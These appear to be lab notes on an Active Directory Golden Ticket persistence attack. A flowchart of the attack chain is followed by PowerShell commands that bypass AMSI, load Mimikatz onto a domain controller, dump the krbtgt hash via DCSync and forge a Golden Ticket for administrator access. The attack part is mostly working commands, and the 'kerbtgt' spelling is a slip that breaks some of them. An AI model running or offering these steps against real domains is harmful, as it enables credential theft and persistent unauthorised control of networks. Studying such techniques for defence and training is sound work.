### Golden Ticket Attack: Persistence
```mermaid
flowchart LR
    %% Node Styling
    classDef default fill:#1f2937,stroke:#4b5563,stroke-width:2px,color:#fff;
    classDef critical fill:#7f1d1d,stroke:#ef4444,stroke-width:2px,color:#fff;

    A[Reconnaissance] --> B[Enumeration]
    B --> C[Local Privilege Escalation]
    C --> D[Admin Reconnaissance]
    D --> E[Lateral Movement]
    E --> F[Domain Admin]
    F --> G[Cross-Domain]
    G --> H[Persistence]

    %% Apply highlight to critical milestone
    class H critical;
```
#### Golden Ticket Reqs
- Domain SID
- Kerbtgt hash
- Domain Name
- SIDS (cross forest)

```sh
Enter-PSSession $sess -Verbose #now we are into the app_svc which has access to the DC
whoami #confirm app_svc
..\Invoke-Mimikatz.ps1
# USE AMSI.FAIL and break the AMSI for the session using the obfuscator tool
Invoke-Command -Session $sess -FilePath .\Invoke-Mimikatz.ps1 #the DC-01 server session now should have mimikatz
Enter-PSSession -Session $sess # of the DC-01 
Invoke-Mimikatz -Command '" lsadump::dcsync /user:cyberwarfare \kerbtgt"'
# Get the Domain SID
whoami /all
# Forge GoldenTicket
Invoke-Mimikatz -Command '"kerberos::golden 
/user:administrator
/domain: cyberwarfare.corp
/sid:<domainsid>
/kerbtgt:<hash>
/startoffset:0
/endin:600 #10 min
/renewmax:10080
/ptt
"'
```